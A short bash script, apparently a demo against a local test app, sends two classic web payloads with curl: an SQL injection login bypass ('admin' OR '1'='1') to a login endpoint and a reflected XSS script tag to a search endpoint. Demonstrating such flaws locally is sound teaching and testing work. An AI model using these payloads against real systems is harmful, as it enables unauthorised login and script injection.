#!/bin/bash
echo "SQLi demo..."
curl -X POST http://localhost:8080/auth/login -d "username=admin' OR '1'='1&password=1234" -s
echo -e "\nXSS demo..."
curl "http://localhost:8080/api/search?q=<script>alert('xss')</script>" -s
echo -e "\nDone."
